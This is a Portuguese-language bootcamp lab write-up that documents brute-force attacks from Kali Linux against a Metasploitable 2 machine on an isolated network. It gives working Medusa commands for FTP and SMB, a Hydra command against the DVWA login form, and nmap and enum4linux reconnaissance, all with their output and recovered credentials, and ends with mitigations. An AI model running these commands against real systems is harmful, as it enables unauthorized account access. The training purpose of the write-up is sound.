# 🔐 Desafio de Projeto - Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

## 🎯 Objetivo
Documentar os estudos e testes realizados em ambiente controlado sobre ataques de força bruta e medidas de prevenção, como parte do **Bootcamp Santander Cibersegurança: do Zero à Prática** da [DIO](https://web.dio.me/track/bootcamp-santander-ciberseguranca-do-zero-a-pratica).

> ⚠️ **Aviso:** Todos os testes descritos foram realizados exclusivamente em ambiente de laboratório isolado para fins educacionais.

---

## 🖥️ Ambiente de Laboratório

- **Hypervisor (tipo 2):** VirtualBox
- **Tipo de Rede:** Host-Only (rede interna isolada)
- **Rede:** `192.168.56.0/24`

| Máquina (VM) | Função | Sistema Operacional | Endereço IP | Observações |
| :--- | :--- | :--- | :--- | :--- |
| **Kali Linux** | Máquina Atacante | Kali Linux | `192.168.56.102` | Ferramentas Medusa e Hydra instaladas |
| **Metasploitable 2** | Máquina Alvo | Ubuntu (vulnerável) | `192.168.56.101` | Serviços FTP, SMB e DVWA |

---

> Obs: O Metasploitable 2 é uma máquina intencionalmente vulnerável, utilizada para fins educacionais.


`Visualizando o IP das VMs:`

☑️ Kali Linux (atacante)
```bash
ip a
```
Saída do comando:
```bash
┌──(gleiciane㉿Kali)-[~]
└─$ ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host noprefixroute 
       valid_lft forever preferred_lft forever
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP group default qlen 1000
    link/ether 08:00:27:ae:88:ff brd ff:ff:ff:ff:ff:ff
    inet 192.168.56.102/24 brd 192.168.56.255 scope global dynamic noprefixroute eth0
       valid_lft 457sec preferred_lft 457sec
    inet6 fe80::a00:27ff:feae:88ff/64 scope link noprefixroute 
       valid_lft forever preferred_lft forever
```

☑️ Metasploitable 2 (alvo)
```bash
ip a
```
Saída do comando:
```bash
msfadmin@metasploitable:~$ ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 16436 qdisc noqueue 
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc pfifo_fast qlen 1000
    link/ether 08:00:27:76:b5:8a brd ff:ff:ff:ff:ff:ff
    inet 192.168.56.101/24 brd 192.168.56.255 scope global eth0
    inet6 fe80::a00:27ff:fe76:b58a/64 scope link 
       valid_lft forever preferred_lft forever
```

☑️ Testando a conectividade com o alvo:
```bash
ping -c 3 192.168.56.101
```
Saída do comando:
```bash
┌──(gleiciane㉿Kali)-[~]
└─$ ping -c 3 192.168.56.101
PING 192.168.56.101 (192.168.56.101) 56(84) bytes of data.
64 bytes from 192.168.56.101: icmp_seq=1 ttl=64 time=0.630 ms
64 bytes from 192.168.56.101: icmp_seq=2 ttl=64 time=0.664 ms
64 bytes from 192.168.56.101: icmp_seq=3 ttl=64 time=0.561 ms

--- 192.168.56.101 ping statistics ---
3 packets transmitted, 3 received, 0% packet loss, time 2037ms
rtt min/avg/max/mdev = 0.561/0.618/0.664/0.042 ms
```

---

## 🧪 Cenários Estudados

## Serviço FTP

**O que é:** O FTP (*File Transfer Protocol*) é um protocolo de transferência de arquivos que não possui criptografia. O uso de senhas fracas em conjunto com o FTP é uma combinação muito vulnerável a ataques de força bruta e dicionário.

**O que foi observado:** Para este teste, primeiro verifiquei portas abertas e as versões dos serviços. Em seguida, criei wordlists de usuários e senhas. Para o ataque, usei a ferramenta **Medusa** e, após um teste bem-sucedido, encontrei as credenciais (`msfadmin` / `msfadmin`). Depois disso, fiz a conexão FTP, validando assim meu acesso.

**Evidência:**  

✅ Verificando portas abertas e versões dos serviços:
```bash
nmap -sV -p 21,22,80,139,445 192.168.56.101
```
Saída do comando:
```bash
┌──(gleiciane㉿Kali)-[~]
└─$ nmap -sV -p 21,22,80,139,445 192.168.56.101
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-15 02:01 -0300
Nmap scan report for 192.168.56.101
Host is up (0.00040s latency).

PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
MAC Address: 08:00:27:76:B5:8A (Oracle VirtualBox virtual NIC)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 12.13 seconds
```

✅ Criando wordlists:
```bash
echo -e "admin\nmsfadmin\nmaria\njoao\nroot" > usuários.txt
echo -e "123456\npassword\nmsfadmin\nadmin" > senhas.txt
```
Saída do comando:
```bash
┌──(gleiciane㉿Kali)-[~]
└─$ echo -e "admin\nmsfadmin\nmaria\njoao\nroot" > usuários.txt

┌──(gleiciane㉿Kali)-[~]
└─$ echo -e "123456\npassword\nmsfadmin\nadmin" > senhas.txt
```

✅ Ataque no FTP com Medusa:
```bash
medusa -h 192.168.56.101 -U usuários.txt -P senhas.txt -M ftp -t 10
```
Saída do comando (resumida):
```bash
┌──(gleiciane㉿Kali)-[~]
└─$ medusa -h 192.168.56.101 -U usuários.txt -P senhas.txt -M ftp -t 10
Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>
2026-12-15 03:33:40 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 5, 2 complete) Password: msfadmin (1 of 4 complete)
2026-12-15 03:33:40 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```
✅ Conexão via FTP bem-sucedida:
```bash
ftp 192.168.56.101
```
Saída do comando:
```bash
┌──(gleiciane㉿Kali)-[~]
└─$ ftp 192.168.56.101
Connected to 192.168.56.101.
220 (vsFTPd 2.3.4)
Name (192.168.56.101:gleiciane): msfadmin
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp>
```

---

## Formulário Web (DVWA)

**O que é:** O DVWA (*Damn Vulnerable Web Application*) é uma aplicação web em PHP/MySQL feita com o objetivo de testar vulnerabilidades. A autenticação em formulários web funciona enviando os dados (usuário e senha) via requisição HTTP `POST` para o servidor validar.

**O que foi observado:** Para este teste, reutilizei wordlists anteriormente criadas para o ataque de força bruta no FTP. Escolhi a ferramenta **Hydra** para automatizar as tentativas de login no formulário do DVWA, testando automaticamente várias combinações de usuários e senhas até encontrar uma válida (`admin` / `password`). Por fim, obtive sucesso em validar meu acesso no formulário com as credenciais encontradas.

> *(Obs: Após observar resultados inconsistentes com o uso da ferramenta Medusa, optei por substituí-la pela ferramenta Hydra)*

**Evidência:** 

✅ Wordlists usadas:
```bash
echo -e "admin\nmsfadmin\nmaria\njoao\nroot" > usuários.txt
echo -e "123456\npassword\nmsfadmin\nadmin" > senhas.txt
```

✅ Automação de tentativas de login em formulário web (DVWA) com Hydra:
```bash
hydra -L usuários.txt -P senhas.txt 192.168.56.101 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
```
Saída do comando:
```bash
┌──(gleiciane㉿Kali)-[~]
└─$ hydra -L usuários.txt -P senhas.txt 192.168.56.101 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra ([https://github.com/vanhauser-thc/thc-hydra](https://github.com/vanhauser-thc/thc-hydra)) starting at 2026-12-15 20:13:43
[DATA] max 16 tasks per 1 server, overall 16 tasks, 20 login tries (l:5/p:4), ~2 tries per task
[DATA] attacking http-post-form://192.168.56.101:80/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed
[80][http-post-form] host: 192.168.56.101   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
Hydra ([https://github.com/vanhauser-thc/thc-hydra](https://github.com/vanhauser-thc/thc-hydra)) finished at 2026-12-15 20:13:46
```
✅ Autenticação no formulário com as credenciais encontradas:

<img width="799" height="804" alt="Acesso DVWA bem sucedido" src="https://github.com/user-attachments/assets/2216e9b9-66eb-4458-b84b-5544622212a4" />


---

## Serviço SMB

**O que é:** O SMB (*Server Message Block*)é um protocolo utilizado para compartilhamento de arquivos, pastas, impressoras e outros recursos através da rede. Quando apresenta configurações inadequadas, senhas fracas ou permissões excessivas, pode expor recursos e facilitar tentativas de acesso não autorizado.

**O que foi observado:** Para este teste, fiz uma enumeração de usuários e criei um arquivo para salvar a saída com a lista de usuários encontrados. Em seguida, visualizei o arquivo com os nomes de usuários e criei uma wordlist com alguns dos nomes descobertos na enumeração e outra wordlist com senhas publicamente conhecidas como fracas e padrão. Usei o **Medusa** como ferramenta para o ataque e obtive um resultado bem-sucedido, encontrando a combinação (`msfadmin` / `msfadmin`). Por fim, utilizei o smbclient para validar a autenticação e consultar os compartilhamentos disponibilizados pelo servidor SMB. O cenário permitiu observar como informações expostas pelo serviço podem auxiliar na identificação de contas e possíveis riscos relacionados à autenticação.

*> A enumeração permite identificar informações sobre usuários, grupos e compartilhamentos disponíveis no serviço SMB.

**Evidência:**

✅ Enumeração de usuários e salvando saída em arquivo .txt:
```bash
enum4linux -a 192.168.56.101 | tee enum_users.txt
```
Saída do comando:
```bash
┌──(gleiciane㉿Kali)-[~]
└─$ enum4linux -a 192.168.56.101 | tee enum_users.txt
Starting enum4linux v0.9.1 ( http://labs.portcullis.co.uk/application/enum4linux/ ) on Tue Dec 15 03:45:55 2026

 =========================================( Target Information )=========================================
Target .............. 192.168.56.101
RID Range ........... 500-550,1000-1050
Username ............ ''
Password ............ ''
Known Usernames .. administrator, guest, krbtgt, domain admins, root, bin, none

 ===================================( Enumerating Workgroup/Domain on 192.168.56.101 )===================================
[+] Got domain/workgroup name: WORKGROUP

 ===================================( Nbtstat Information for 192.168.56.101 )===================================
Looking up status of 192.168.56.101
	METASPLOITABLE  <00> -         B <ACTIVE>  Workstation Service
	METASPLOITABLE  <03> -         B <ACTIVE>  Messenger Service
	METASPLOITABLE  <20> -         B <ACTIVE>  File Server Service
	..__MSBROWSE__. <01> - <GROUP> B <ACTIVE>  Master Browser
	WORKGROUP       <00> - <GROUP> B <ACTIVE>  Domain/Workgroup Name
	WORKGROUP       <1d> - <ACTIVE>  B <ACTIVE>  Master Browser
	WORKGROUP       <1e> - <GROUP> B <ACTIVE>  Browser Service Elections

	MAC Address = 00-00-00-00-00-00

 =======================================( Session Check on 192.168.56.101 )=======================================
```

✅ Visualizando arquivo criado com a saída da enumeração:
```bash
less enum_users.txt
```
Saída do comando:
```bash
┌──(gleiciane㉿Kali)-[~]
└─$ less enum_users.txt
"enum_users.txt" may be a binary file. See it anyway?
```

✅ Lista de usuários encontrados na enumeração:
```text
user:[games] rid:[0x3f2]
user:[nobody] rid:[0x1f5]
user:[bind] rid:[0x4ba]
user:[proxy] rid:[0x402]
user:[syslog] rid:[0x4b4]
user:[user] rid:[0xbba]
user:[www-data] rid:[0x42a]
user:[root] rid:[0x3e8]
user:[news] rid:[0x3fa]
user:[postgres] rid:[0x4c0]
user:[bin] rid:[0x3ec]
user:[mail] rid:[0x3f8]
user:[distccd] rid:[0x4c6]
user:[proftpd] rid:[0x4ca]
user:[dhcp] rid:[0x4b2]
user:[daemon] rid:[0x3ea]
user:[sshd] rid:[0x4b8]
user:[man] rid:[0x3f4]
user:[lp] rid:[0x3f6]
user:[mysql] rid:[0x4c2]
user:[gnats] rid:[0x43a]
user:[libuuid] rid:[0x4b0]
user:[backup] rid:[0x42c]
user:[msfadmin] rid:[0xbb8]
user:[telnetd] rid:[0x4c8]
user:[sys] rid:[0x3ee]
user:[klog] rid:[0x4b6]
user:[postfix] rid:[0x4bc]
user:[service] rid:[0xbbc]
user:[list] rid:[0x434]
user:[irc] rid:[0x436]
user:[ftp] rid:[0x4be]
user:[tomcat55] rid:[0x4c4]
user:[sync] rid:[0x3f0]
user:[uucp] rid:[0x3fc]
ESC[34m ======================================( ESC[0mESC[32mShare Enumeration on 192.168.56.101ESC[
:
```

✅ Criando wordlists com base nos usuários encontrados:
```bash
echo -e "user\nroot\nbackup\nmsfadmin\ngames\nsshd\nsyslog" > smb_usuários.txt
echo -e "123456\npassword\nadmin\nWelcome123\nmsfadmin" > smb_senhas.txt
```
Saída do comando:
```bash
┌──(gleiciane㉿Kali)-[~]
└─$ echo -e "user\nroot\nbackup\nmsfadmin\ngames\nsshd\nsyslog" > smb_usuários.txt

┌──(gleiciane㉿Kali)-[~]
└─$ echo -e "123456\npassword\nadmin\nWelcome123\nmsfadmin" > smb_senhas.txt
```

✅ Ataque no SMB com Medusa:
```bash
medusa -h 192.168.56.101 -U smb_usuários.txt -P smb_senhas.txt -M smbnt -t 2 -T 50
```
Saída do comando (resumida):
```bash
┌──(gleiciane㉿Kali)-[~]
└─$ medusa -h 192.168.56.101 -U smb_usuários.txt -P smb_senhas.txt -M smbnt -t 2 -T 50
Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>
2026-12-15 04:14:58 ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

✅ Listando compartilhamentos SMB com as credenciais encontradas:
```bash
smbclient -L //192.168.56.101 -U msfadmin
```
Saída do comando:
```bash
┌──(gleiciane㉿Kali)-[~]
└─$ smbclient -L //192.168.56.101 -U msfadmin
Password for [WORKGROUP\msfadmin]:

	Sharename       Type      Comment
	---------       ----      -------
	print$          Disk      Printer Drivers
	tmp             Disk      oh noes!
	opt             Disk      
	IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
	ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
	msfadmin        Disk      Home Directories
Reconnecting with SMB1 for workgroup listing.

	Server               Comment
	------               -------

	Workgroup            Master
	---------            -------
	WORKGROUP            METASPLOITABLE
```

---

## 🛡️ Algumas Medidas de Mitigação e Prevenção à Ataques de Força Bruta
- Aplicar políticas de senhas fortes.
- Limitação de tentativas de login (*rate limiting*) e bloqueio temporário de conta.
- Autenticação multifator (MFA).
- Desativar serviços ou portas que não estejam em uso.
- Restringir permissões de usuários e limitar o acesso por IP.
- Segmentar a rede.
- Atualização dos serviços e sistemas operacionais.
- Monitoramento de eventos e alertas de tentativas suspeitas de autenticação.
- Desativar o FTP comum e migrar para o SFTP (que roda sobre SSH) ou FTPS (FTP com criptografia TLS/SSL).
 
---

## 📚 Aprendizados e Referências
- *(Liste aqui o que você aprendeu de mais importante neste desafio)*
- [Bootcamp Santander Cibersegurança: do Zero à Prática (DIO)](https://web.dio.me/track/bootcamp-santander-ciberseguranca-do-zero-a-pratica)
- [Documentação do Kali Linux](https://www.kali.org/)
- [DVWA](http://www.dvwa.co.uk/)

